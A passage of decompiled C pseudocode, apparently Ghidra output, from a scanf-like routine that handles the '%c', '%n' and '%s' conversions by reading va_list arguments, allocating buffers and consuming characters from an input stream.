          local_630 = local_710[1];
          iVar16 = (uint)local_6f8 + -1;
          iVar19 = local_630._8_4_;
          if (iVar16 != 0) {
            bVar13 = false;
            iVar45 = local_630._8_4_;
            do {
              if (-1 < iVar45) goto LAB_00429850;
              iVar45 = iVar45 + 8;
              if (0 < iVar45) {
                iVar16 = iVar16 + -1;
                uVar26 = uVar26 + 0xf & 0xfffffffffffffff8;
                bVar13 = true;
                goto joined_r0x0042984c;
              }
              iVar16 = iVar16 + -1;
              bVar13 = true;
            } while (iVar16 != 0);
            goto LAB_00429874;
          }
          goto LAB_00429884;
        }
        if ((int)local_670._8_4_ < 0) {
          local_670._8_4_ = local_670._8_4_ + 8;
          if ((int)local_670._8_4_ < 1) {
            plVar24 = (long *)(lStack_678 + (int)uVar40);
            goto LAB_00425374;
          }
        }
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
        goto LAB_00425374;
      }
      if ((uint)local_6f8 != 0) {
        plVar24 = *(long **)*local_710;
        local_640 = *local_710;
        uStack_6c8 = *(ulong *)(local_710[1] + 8);
        local_630 = local_710[1];
        iVar16 = (uint)local_6f8 + -1;
        iVar19 = (uint)uStack_6c8;
        if (iVar16 == 0) goto LAB_00425330;
        bVar13 = false;
        iVar45 = (uint)uStack_6c8;
        do {
          plVar30 = plVar24;
          if (-1 < iVar45) goto LAB_00425300;
          iVar45 = iVar45 + 8;
          if (0 < iVar45) {
            iVar16 = iVar16 + -1;
            plVar30 = (long *)((long)plVar24 + 0xfU & 0xfffffffffffffff8);
            bVar13 = true;
            if (iVar16 == 0) goto LAB_00427c10;
            goto LAB_00425300;
          }
          iVar16 = iVar16 + -1;
          bVar13 = true;
        } while (iVar16 != 0);
        bVar34 = false;
        goto LAB_00425320;
      }
      if ((int)local_670._8_4_ < 0) {
        local_670._8_4_ = local_670._8_4_ + 8;
        if (0 < (int)local_670._8_4_) goto LAB_00421b88;
        plVar24 = (long *)(lStack_678 + (int)uVar40);
      }
      else {
LAB_00421b88:
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
      }
      goto LAB_00421b98;
    }
    goto LAB_00421c4c;
  case 99:
    uVar47 = 0xffffffff;
code_r0x00421930:
    uVar15 = (uint)local_6c0;
    if (((ulong)local_6c0 & 1) == 0) {
      uVar21 = (ulong)local_6c0 & 8;
      if (uVar14 == 0xffffffff) {
        uVar14 = 1;
      }
      if (((uint)local_6c0 >> 3 & 1) == 0) {
        uVar18 = local_670._8_4_;
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (((ulong)local_6c0 & 0x2100) == 0) {
          if ((uint)local_6f8 != 0) {
            uVar48 = *(ulong *)*local_710;
            local_640 = *local_710;
            local_630 = local_710[1];
            iVar16 = (uint)local_6f8 + -1;
            iVar19 = local_630._8_4_;
            if (iVar16 != 0) {
              bVar13 = false;
              iVar45 = local_630._8_4_;
              do {
                if (-1 < iVar45) goto LAB_004262b0;
                iVar45 = iVar45 + 8;
                if (0 < iVar45) {
                  iVar16 = iVar16 + -1;
                  uVar48 = uVar48 + 0xf & 0xfffffffffffffff8;
                  bVar13 = true;
                  goto joined_r0x004262ac;
                }
                iVar16 = iVar16 + -1;
                bVar13 = true;
              } while (iVar16 != 0);
              goto LAB_004262d4;
            }
            goto LAB_004262e4;
          }
          if ((int)local_670._8_4_ < 0) {
            local_670._8_4_ = local_670._8_4_ + 8;
            if ((int)local_670._8_4_ < 1) {
              plVar24 = (long *)(lStack_678 + (int)uVar18);
              goto LAB_00425944;
            }
          }
          plVar24 = local_680;
          local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
          goto LAB_00425944;
        }
        if ((uint)local_6f8 != 0) {
          uVar48 = *(ulong *)*local_710;
          local_640 = *local_710;
          local_630 = local_710[1];
          iVar16 = (uint)local_6f8 + -1;
          iVar19 = local_630._8_4_;
          if (iVar16 != 0) {
            bVar13 = false;
            iVar45 = local_630._8_4_;
            do {
              if (-1 < iVar45) goto LAB_0042610c;
              iVar45 = iVar45 + 8;
              if (0 < iVar45) {
                iVar16 = iVar16 + -1;
                uVar48 = uVar48 + 0xf & 0xfffffffffffffff8;
                bVar13 = true;
                goto joined_r0x00426108;
              }
              iVar16 = iVar16 + -1;
              bVar13 = true;
            } while (iVar16 != 0);
            goto LAB_00426130;
          }
          goto LAB_00426140;
        }
        if ((int)local_670._8_4_ < 0) {
          local_670._8_4_ = local_670._8_4_ + 8;
          if ((int)local_670._8_4_ < 1) {
            plVar24 = (long *)(lStack_678 + (int)uVar18);
            goto LAB_00421988;
          }
        }
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
        goto LAB_00421988;
      }
      goto LAB_00421a38;
    }
code_r0x00420be8:
    if (uVar14 == 0xffffffff) {
      uVar14 = 1;
    }
    if (((uint)local_6c0 >> 3 & 1) == 0) goto LAB_00420bfc;
    uVar21 = 8;
    goto LAB_00420cf4;
  case 0x6e:
    uVar47 = 0xffffffff;
code_r0x004218c8:
    pauVar59 = pauVar23;
    uVar14 = (uint)local_6c0;
    if ((uVar14 >> 3 & 1) != 0) goto LAB_0042191c;
    uVar15 = uVar14 & 1;
    uVar18 = local_670._8_4_;
    if (((ulong)local_6c0 & 1) == 0) {
      if ((uVar14 >> 2 & 1) == 0) {
        uVar15 = uVar14 & 0x200;
        if ((uVar14 >> 9 & 1) != 0) {
          if ((uint)local_6f8 != 0) {
            uVar21 = *(ulong *)*local_710;
            local_640 = *local_710;
            local_630 = local_710[1];
            iVar16 = (uint)local_6f8 + -1;
            iVar19 = local_630._8_4_;
            if (iVar16 != 0) {
              bVar13 = false;
              iVar45 = local_630._8_4_;
              do {
                if (-1 < iVar45) goto LAB_00429d40;
                iVar45 = iVar45 + 8;
                if (0 < iVar45) {
                  iVar16 = iVar16 + -1;
                  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
                  bVar13 = true;
                  goto joined_r0x00429d3c;
                }
                iVar16 = iVar16 + -1;
                bVar13 = true;
              } while (iVar16 != 0);
              goto LAB_00429d64;
            }
            goto LAB_00429d74;
          }
          if ((int)local_670._8_4_ < 0) {
            local_670._8_4_ = local_670._8_4_ + 8;
            if ((int)local_670._8_4_ < 1) {
              plVar24 = (long *)(lStack_678 + (int)uVar18);
              goto LAB_00425d14;
            }
          }
          plVar24 = local_680;
          local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
          goto LAB_00425d14;
        }
        if ((uint)local_6f8 != 0) {
          uVar21 = *(ulong *)*local_710;
          local_640 = *local_710;
          local_630 = local_710[1];
          iVar16 = (uint)local_6f8 + -1;
          iVar19 = local_630._8_4_;
          if (iVar16 != 0) {
            bVar13 = false;
            iVar45 = local_630._8_4_;
            do {
              if (-1 < iVar45) goto LAB_0042969c;
              iVar45 = iVar45 + 8;
              if (0 < iVar45) {
                iVar16 = iVar16 + -1;
                uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
                bVar13 = true;
                goto joined_r0x00429698;
              }
              iVar16 = iVar16 + -1;
              bVar13 = true;
            } while (iVar16 != 0);
            goto LAB_004296c0;
          }
          goto LAB_004296d0;
        }
        if ((int)local_670._8_4_ < 0) {
          local_670._8_4_ = local_670._8_4_ + 8;
          if ((int)local_670._8_4_ < 1) {
            plVar24 = (long *)(lStack_678 + (int)uVar18);
            goto LAB_00425a68;
          }
        }
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
        goto LAB_00425a68;
      }
      if ((uint)local_6f8 != 0) {
        uVar21 = *(ulong *)*local_710;
        local_640 = *local_710;
        local_630 = local_710[1];
        iVar16 = (uint)local_6f8 + -1;
        iVar19 = local_630._8_4_;
        if (iVar16 != 0) {
          bVar13 = false;
          iVar45 = local_630._8_4_;
          do {
            if (-1 < iVar45) goto LAB_00428d24;
            iVar45 = iVar45 + 8;
            if (0 < iVar45) {
              iVar16 = iVar16 + -1;
              uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
              bVar13 = true;
              goto joined_r0x00428d20;
            }
            iVar16 = iVar16 + -1;
            bVar13 = true;
          } while (iVar16 != 0);
          goto LAB_00428d48;
        }
        goto LAB_00428d58;
      }
      if ((int)local_670._8_4_ < 0) {
        local_670._8_4_ = local_670._8_4_ + 8;
        if ((int)local_670._8_4_ < 1) {
          plVar24 = (long *)(lStack_678 + (int)uVar18);
          goto LAB_00424388;
        }
      }
      plVar24 = local_680;
      local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
      goto LAB_00424388;
    }
    if ((uint)local_6f8 != 0) {
      local_640 = *local_710;
      uStack_6b8 = *(undefined8 *)(local_710[1] + 8);
      local_6c0 = *(undefined1 (**) [16])local_710[1];
      local_630 = local_710[1];
      plVar24 = local_640._0_8_;
      iVar16 = (uint)local_6f8 + -1;
      iVar19 = (int)uStack_6b8;
      if (iVar16 == 0) goto LAB_00425174;
      bVar13 = false;
      iVar45 = (int)uStack_6b8;
      do {
        plVar30 = plVar24;
        if (-1 < iVar45) goto LAB_00425144;
        iVar45 = iVar45 + 8;
        if (0 < iVar45) {
          iVar16 = iVar16 + -1;
          plVar30 = (long *)((long)plVar24 + 0xfU & 0xfffffffffffffff8);
          bVar13 = true;
          if (iVar16 == 0) goto LAB_00426304;
          goto LAB_00425144;
        }
        iVar16 = iVar16 + -1;
        bVar13 = true;
      } while (iVar16 != 0);
      bVar34 = false;
      goto LAB_00425164;
    }
    if ((int)local_670._8_4_ < 0) {
      local_670._8_4_ = local_670._8_4_ + 8;
      if (0 < (int)local_670._8_4_) goto LAB_00421904;
      plVar24 = (long *)(lStack_678 + (int)uVar18);
    }
    else {
LAB_00421904:
      plVar24 = local_680;
      local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
    }
    goto LAB_00421914;
  case 0x73:
    if (((ulong)local_6c0 & 1) != 0) goto code_r0x00426cb0;
    if (((uint)local_6c0 >> 3 & 1) == 0) {
      uVar15 = 0xffffffff;
LAB_004264c4:
      uVar18 = local_670._8_4_;
      pauVar58 = local_6a0;
      pauVar57 = local_698;
      if (((ulong)local_6c0 & 0x2100) == 0) {
        if ((uint)local_6f8 != 0) {
          uVar21 = *(ulong *)*local_710;
          local_640 = *local_710;
          local_630 = local_710[1];
          iVar16 = (uint)local_6f8 + -1;
          iVar19 = local_630._8_4_;
          if (iVar16 != 0) {
            bVar13 = false;
            iVar45 = local_630._8_4_;
            do {
              if (-1 < iVar45) goto LAB_00426a4c;
              iVar45 = iVar45 + 8;
              if (0 < iVar45) {
                iVar16 = iVar16 + -1;
                uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
                bVar13 = true;
                goto joined_r0x00426a48;
              }
              iVar16 = iVar16 + -1;
              bVar13 = true;
            } while (iVar16 != 0);
            goto LAB_00426a70;
          }
          goto LAB_00426a80;
        }
        if ((int)local_670._8_4_ < 0) {
          local_670._8_4_ = local_670._8_4_ + 8;
          if ((int)local_670._8_4_ < 1) {
            plVar24 = (long *)(lStack_678 + (int)uVar18);
            goto LAB_00426988;
          }
        }
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
        goto LAB_00426988;
      }
      if ((uint)local_6f8 != 0) {
        local_640 = *local_710;
        uStack_6c8 = *(ulong *)(local_710[1] + 8);
        local_630 = local_710[1];
        plVar24 = local_640._0_8_;
        uVar21 = uStack_6c8 & 0xffffffff;
        iVar16 = (uint)local_6f8 + -1;
        uVar47 = (uint)uStack_6c8;
        if (iVar16 == 0) goto LAB_00426940;
        bVar13 = false;
        do {
          plVar30 = plVar24;
          if (-1 < (int)uVar21) goto LAB_00426910;
          uVar17 = (int)uVar21 + 8;
          uVar21 = (ulong)uVar17;
          if (0 < (int)uVar17) {
            iVar16 = iVar16 + -1;
            plVar30 = (long *)((long)plVar24 + 0xfU & 0xfffffffffffffff8);
            bVar13 = true;
            if (iVar16 == 0) goto LAB_00426af8;
            goto LAB_00426910;
          }
          iVar16 = iVar16 + -1;
          bVar13 = true;
        } while (iVar16 != 0);
        bVar34 = false;
        goto LAB_00426930;
      }
      if ((int)local_670._8_4_ < 0) {
        local_670._8_4_ = local_670._8_4_ + 8;
        if (0 < (int)local_670._8_4_) goto LAB_004264f8;
        plVar24 = (long *)(lStack_678 + (int)uVar18);
      }
      else {
LAB_004264f8:
        plVar24 = local_680;
        local_680 = (long *)((long)local_680 + 0xfU & 0xfffffffffffffff8);
      }
      goto LAB_00426508;
    }
    goto LAB_00426c80;
  default:
    goto switchD_0042044c_default;
  }
  goto LAB_00421530;
joined_r0x00426a48:
  if (iVar16 == 0) goto LAB_00426ad4;
LAB_00426a4c:
  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_00426ad4;
  uVar21 = uVar21 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00426a48;
LAB_00426ad4:
  local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
  local_640._0_8_ = uVar21;
LAB_00426a70:
  if (bVar13) {
    local_630._8_4_ = iVar45;
    iVar19 = iVar45;
  }
LAB_00426a80:
  if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
    plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
  }
  else {
    plVar24 = (long *)local_640._0_8_;
    local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
  }
LAB_00426988:
  local_738 = (undefined1 (*) [16])*plVar24;
  if (local_738 == (undefined1 (*) [16])0x0) goto switchD_0042044c_default;
  goto LAB_004265bc;
  while( true ) {
    plVar30 = plVar30 + 1;
    iVar16 = iVar16 + -2;
    if (iVar16 == 0) break;
LAB_00426910:
    uVar17 = (uint)uVar21;
    plVar30 = (long *)((long)plVar30 + 0xfU & 0xfffffffffffffff8);
    if (iVar16 == 1) goto LAB_00426af8;
  }
  bVar34 = true;
LAB_00426930:
  if (bVar34) {
    local_640._0_8_ = plVar30;
    plVar24 = plVar30;
  }
  if (bVar13) {
    uVar47 = uVar17;
  }
LAB_00426940:
  if ((-1 < (int)uVar47) || ((int)(uVar47 + 7) < 0 == SCARRY4(uVar47,7))) goto LAB_0042694c;
  plVar24 = (long *)(local_640._8_8_ + (long)(int)uVar47);
LAB_00426508:
  plVar24 = (long *)*plVar24;
  local_6d0 = (undefined1 (*) [16])plVar24;
  if (plVar24 == (long *)0x0) goto switchD_0042044c_default;
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
  local_6f8 = (undefined1 (*) [16])CONCAT44(local_6f8._4_4_,uVar15);
  local_708 = pauVar56;
  local_700 = pauVar53;
  local_738 = (undefined1 (*) [16])FUN_00439ba0(100);
  pauVar53 = local_700;
  pauVar56 = local_708;
  *plVar24 = (long)local_738;
  if (local_738 == (undefined1 (*) [16])0x0) {
    uVar18 = (int)local_6a8;
    if (((ulong)local_6c0 & 0x2000) != 0) {
      uVar18 = 0xffffffff;
    }
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,uVar18);
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    goto switchD_0042044c_default;
  }
  uVar14 = (uint)local_6f0;
  uVar15 = (uint)local_6f8;
  if (local_718 == (ulong *)0x0) {
LAB_00426854:
    puVar12 = puVar11 + -0x110;
    *(undefined8 *)(puVar11 + -0x108) = 0;
    *(undefined8 *)(puVar11 + -0x100) = 0;
    *(ulong **)(puVar11 + -0xf8) = local_718;
    uVar21 = 1;
    uVar48 = 0;
    local_718 = (ulong *)(puVar11 + -0x100);
  }
  else {
    uVar48 = *local_718;
    uVar21 = uVar48 + 1;
    puVar12 = puVar11;
    if (uVar48 == 0x20) goto LAB_00426854;
  }
  puVar10 = local_718;
  *local_718 = uVar21;
  puVar10[uVar48 + 2] = (ulong)local_6d0;
  local_708 = (undefined1 (*) [16])0x64;
  puVar11 = puVar12;
LAB_004265bc:
  if (uVar15 == 0xffffffff) {
LAB_00426c80:
    *(int *)((long)*pauVar56 + (long)*local_6b0) = local_6d4;
LAB_00426b8c:
    iVar16 = (int)local_6a8;
    if ((int)local_6a8 == 0) {
      iVar16 = -1;
    }
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,iVar16);
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    goto switchD_0042044c_default;
  }
  bVar13 = false;
  local_6f8 = pauVar53;
  pauVar59 = pauVar23;
LAB_004265c8:
  pbVar43 = *(undefined **)((long)*pauVar46 + 8);
  if (pbVar43 < *(byte **)pauVar46[1]) {
    *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
    uVar47 = (uint)*pbVar43;
    pauVar53 = local_6f8;
  }
  else {
    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
    local_700 = pauVar56;
    uVar47 = FUN_0042e8ac(pauVar46);
    pauVar53 = local_6f8;
    pauVar56 = local_700;
    uVar14 = (uint)local_6f0;
    if (uVar47 == 0xffffffff) goto LAB_00426b8c;
  }
  pauVar23 = local_738;
  pauVar27 = local_708;
  if ((*(ushort *)(*(undefined **)((long)pauVar53[6] + 8) + (long)(int)uVar47 * 2) >> 0xd & 1) == 0)
  {
    uVar21 = (ulong)local_6c0 & 0x2100;
    pauVar58 = local_738;
    local_6f8 = pauVar56;
    local_6f0 = pauVar41;
    do {
      pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
      pauVar23 = pauVar58;
      if (!bVar13) {
        pauVar23 = (undefined1 (*) [16])((long)*pauVar58 + 1);
        (*pauVar58)[0] = (byte)uVar47;
        if ((uVar21 != 0) &&
           (pauVar23 == (undefined1 (*) [16])((long)*pauVar27 + *(long *)local_6d0))) {
          local_700 = (undefined1 (*) [16])((long)pauVar27 << 1);
          lVar51 = FUN_0043a6b0(*(long *)local_6d0,local_700);
          if (lVar51 == 0) {
            pauVar41 = (undefined1 (*) [16])((long)*pauVar27 + 1);
            lVar51 = FUN_0043a6b0(*(long *)local_6d0,pauVar41);
            if (lVar51 == 0) {
              pauVar58 = local_6a0;
              pauVar57 = local_698;
              if (((uint)local_6c0 >> 0xd & 1) == 0) {
                *(byte *)((long)pauVar27[-1] + *(long *)local_6d0 + 0xf) = 0;
                local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,(int)local_6a8 + 1);
                local_6d0 = (undefined1 (*) [16])0x0;
              }
              else {
                local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,0xffffffff);
              }
              goto switchD_0042044c_default;
            }
            pauVar23 = (undefined1 (*) [16])((long)*pauVar27 + lVar51);
            *(long *)local_6d0 = lVar51;
            pauVar27 = pauVar41;
          }
          else {
            pauVar23 = (undefined1 (*) [16])((long)*pauVar27 + lVar51);
            *(long *)local_6d0 = lVar51;
            pauVar27 = local_700;
          }
        }
      }
      if ((0 < (int)uVar14) && (uVar14 = uVar14 - 1, pauVar41 = local_6f0, uVar14 == 0))
      goto LAB_004266fc;
      pbVar43 = *(undefined **)((long)*pauVar46 + 8);
      if (pbVar43 < *(byte **)pauVar46[1]) {
        *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
        uVar47 = (uint)*pbVar43;
      }
      else {
        uVar47 = FUN_0042e8ac(pauVar46);
        if (uVar47 == 0xffffffff) {
          local_6d4 = *(int *)((long)*local_6f8 + (long)*local_6b0);
          uVar47 = 0xffffffff;
          pauVar41 = local_6f0;
          goto LAB_004266fc;
        }
      }
      pauVar58 = pauVar23;
      pauVar41 = local_6f0;
    } while ((*(ushort *)(*(undefined **)((long)pauVar53[6] + 8) + (long)(int)uVar47 * 2) >> 0xd & 1
             ) == 0);
  }
  local_708 = pauVar27;
  local_738 = pauVar23;
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar47);
  local_6f8 = pauVar53;
  FUN_0042f3ec(pauVar46,uVar47 & 0xff);
  pauVar53 = local_6f8;
  uVar47 = (uint)local_6f0;
  pauVar23 = local_738;
  pauVar27 = local_708;
LAB_004266fc:
  local_708 = pauVar27;
  local_738 = pauVar23;
  pauVar23 = local_6d0;
  if (!bVar13) {
    pauVar27 = (undefined1 (*) [16])((long)*local_738 + 1);
    (*local_738)[0] = 0;
    if ((((ulong)local_6c0 & 0x2100) != 0) &&
       ((undefined1 (*) [16])((long)pauVar27 - *(long *)local_6d0) != local_708)) {
      local_6c0 = (undefined1 (*) [16])CONCAT44(local_6c0._4_4_,uVar47);
      local_6d0 = pauVar53;
      lVar51 = FUN_0043a6b0();
      pauVar53 = local_6d0;
      uVar47 = (uint)local_6c0;
      if (lVar51 != 0) {
        *(long *)pauVar23 = lVar51;
      }
    }
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,(int)local_6a8 + 1);
    local_6d0 = (undefined1 (*) [16])0x0;
    uVar15 = 0;
    local_738 = pauVar27;
    goto LAB_00420220;
  }
  goto LAB_0042191c;
LAB_00426af8:
  plVar24 = plVar30;
  local_640._0_8_ = plVar24;
  if (!bVar13) goto LAB_00426940;
LAB_0042694c:
  local_640._0_8_ = (long)plVar24 + 0xfU & 0xfffffffffffffff8;
  goto LAB_00426508;
joined_r0x00429d3c:
  if (iVar16 == 0) goto LAB_00429dc4;
LAB_00429d40:
  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_00429dc4;
  uVar21 = uVar21 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00429d3c;
LAB_00429dc4:
  local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
  local_640._0_8_ = uVar21;
LAB_00429d64:
  if (bVar13) {
    local_630._8_4_ = iVar45;
    iVar19 = iVar45;
  }
LAB_00429d74:
  if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
    plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
  }
  else {
    plVar24 = (long *)local_640._0_8_;
    local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
  }
LAB_00425d14:
  uVar15 = 0;
  *(char *)*plVar24 = (char)pauVar59;
  goto LAB_00420220;
joined_r0x00429698:
  if (iVar16 == 0) goto LAB_00429710;
LAB_0042969c:
  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_00429710;
  uVar21 = uVar21 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00429698;
LAB_00429710:
  local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
  local_640._0_8_ = uVar21;
LAB_004296c0:
  if (bVar13) {
    local_630._8_4_ = iVar45;
    iVar19 = iVar45;
  }
LAB_004296d0:
  if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
    plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
  }
  else {
    plVar24 = (long *)local_640._0_8_;
    local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
  }
LAB_00425a68:
  *(int *)*plVar24 = (int)pauVar59;
  goto LAB_00420220;
joined_r0x00428d20:
  if (iVar16 == 0) goto LAB_00428e00;
LAB_00428d24:
  uVar21 = uVar21 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_00428e00;
  uVar21 = uVar21 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00428d20;
LAB_00428e00:
  local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
  local_640._0_8_ = uVar21;
LAB_00428d48:
  if (bVar13) {
    local_630._8_4_ = iVar45;
    iVar19 = iVar45;
  }
LAB_00428d58:
  if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
    plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
  }
  else {
    plVar24 = (long *)local_640._0_8_;
    local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
  }
LAB_00424388:
  *(short *)*plVar24 = (short)pauVar59;
  goto LAB_00420220;
  while( true ) {
    plVar30 = plVar30 + 1;
    iVar16 = iVar16 + -2;
    if (iVar16 == 0) break;
LAB_00425144:
    plVar30 = (long *)((long)plVar30 + 0xfU & 0xfffffffffffffff8);
    if (iVar16 == 1) goto LAB_00426304;
  }
  bVar34 = true;
LAB_00425164:
  if (bVar34) {
    local_640._0_8_ = plVar30;
    plVar24 = plVar30;
  }
  if (bVar13) {
    iVar19 = iVar45;
  }
LAB_00425174:
  if ((-1 < iVar19) || (iVar19 + 7 < 0 == SCARRY4(iVar19,7))) goto LAB_00426310;
  plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
LAB_00421914:
  *(undefined1 (**) [16])*plVar24 = pauVar59;
  goto LAB_0042191c;
LAB_00426304:
  plVar24 = plVar30;
  local_640._0_8_ = plVar24;
  if (!bVar13) goto LAB_00425174;
LAB_00426310:
  local_640._0_8_ = (long)plVar24 + 0xfU & 0xfffffffffffffff8;
  goto LAB_00421914;
joined_r0x004262ac:
  if (iVar16 == 0) goto LAB_0042640c;
LAB_004262b0:
  uVar48 = uVar48 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_0042640c;
  uVar48 = uVar48 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x004262ac;
LAB_0042640c:
  local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
  local_640._0_8_ = uVar48;
LAB_004262d4:
  if (bVar13) {
    local_630._8_4_ = iVar45;
    iVar19 = iVar45;
  }
LAB_004262e4:
  if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
    plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
  }
  else {
    plVar24 = (long *)local_640._0_8_;
    local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
  }
LAB_00425944:
  local_738 = (undefined1 (*) [16])*plVar24;
  if (local_738 == (undefined1 (*) [16])0x0) goto switchD_0042044c_default;
  goto LAB_00421a38;
joined_r0x00426108:
  if (iVar16 == 0) goto LAB_004261c0;
LAB_0042610c:
  uVar48 = uVar48 + 0xf & 0xfffffffffffffff8;
  if (iVar16 == 1) goto LAB_004261c0;
  uVar48 = uVar48 + 8;
  iVar16 = iVar16 + -2;
  goto joined_r0x00426108;
LAB_004261c0:
  local_640._8_8_ = *(undefined8 *)(*local_710 + 8);
  local_640._0_8_ = uVar48;
LAB_00426130:
  if (bVar13) {
    local_630._8_4_ = iVar45;
    iVar19 = iVar45;
  }
LAB_00426140:
  if ((iVar19 < 0) && (iVar19 + 7 < 0 != SCARRY4(iVar19,7))) {
    plVar24 = (long *)(local_640._8_8_ + (long)iVar19);
  }
  else {
    plVar24 = (long *)local_640._0_8_;
    local_640._0_8_ = local_640._0_8_ + 0xf & 0xfffffffffffffff8;
  }
LAB_00421988:
  plVar24 = (long *)*plVar24;
  local_6d0 = (undefined1 (*) [16])plVar24;
  if (plVar24 == (long *)0x0) goto switchD_0042044c_default;
  uVar17 = uVar14;
  if (0x400 < (int)uVar14) {
    uVar17 = 0x400;
  }
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
  local_6f8 = (undefined1 (*) [16])CONCAT44(local_6f8._4_4_,uVar47);
  local_700 = pauVar53;
  local_738 = (undefined1 (*) [16])FUN_00439ba0((undefined1 (*) [16])(long)(int)uVar17);
  pauVar53 = local_700;
  *plVar24 = (long)local_738;
  if (local_738 == (undefined1 (*) [16])0x0) {
    uVar18 = (int)local_6a8;
    if (((ulong)local_6c0 & 0x2000) != 0) {
      uVar18 = 0xffffffff;
    }
    local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,uVar18);
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    goto switchD_0042044c_default;
  }
  uVar14 = (uint)local_6f0;
  uVar47 = (uint)local_6f8;
  if (local_718 == (ulong *)0x0) {
LAB_00425974:
    puVar12 = puVar11 + -0x110;
    *(undefined8 *)(puVar11 + -0x108) = 0;
    *(undefined8 *)(puVar11 + -0x100) = 0;
    *(ulong **)(puVar11 + -0xf8) = local_718;
    uVar48 = 1;
    uVar54 = 0;
    local_718 = (ulong *)(puVar11 + -0x100);
  }
  else {
    uVar54 = *local_718;
    uVar48 = uVar54 + 1;
    puVar12 = puVar11;
    if (uVar54 == 0x20) goto LAB_00425974;
  }
  puVar10 = local_718;
  local_708 = (undefined1 (*) [16])(long)(int)uVar17;
  *local_718 = uVar48;
  puVar10[uVar54 + 2] = (ulong)local_6d0;
  puVar11 = puVar12;
LAB_00421a38:
  if (uVar47 == 0xffffffff) {
    *(int *)local_6b0[5] = local_6d4;
LAB_00423ce4:
    pauVar58 = local_6a0;
    pauVar57 = local_698;
    if ((int)local_6a8 == 0) {
LAB_00423cf0:
      local_6a8 = (undefined1 (*) [16])CONCAT44(local_6a8._4_4_,0xffffffff);
      pauVar58 = local_6a0;
      pauVar57 = local_698;
    }
    goto switchD_0042044c_default;
  }
  pbVar43 = *(undefined **)((long)*pauVar46 + 8);
  if (pbVar43 < *(byte **)pauVar46[1]) {
    *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
    uVar47 = (uint)*pbVar43;
  }
  else {
    local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
    local_6f8 = pauVar53;
    uVar47 = FUN_0042e8ac(pauVar46);
    pauVar53 = local_6f8;
    uVar14 = (uint)local_6f0;
    if (uVar47 == 0xffffffff) goto LAB_00423ce4;
  }
  pauVar27 = local_6d0;
  pauVar59 = (undefined1 (*) [16])((long)*pauVar23 + 1);
  if (uVar21 == 0) {
    uVar21 = (ulong)local_6c0 & 0x2100;
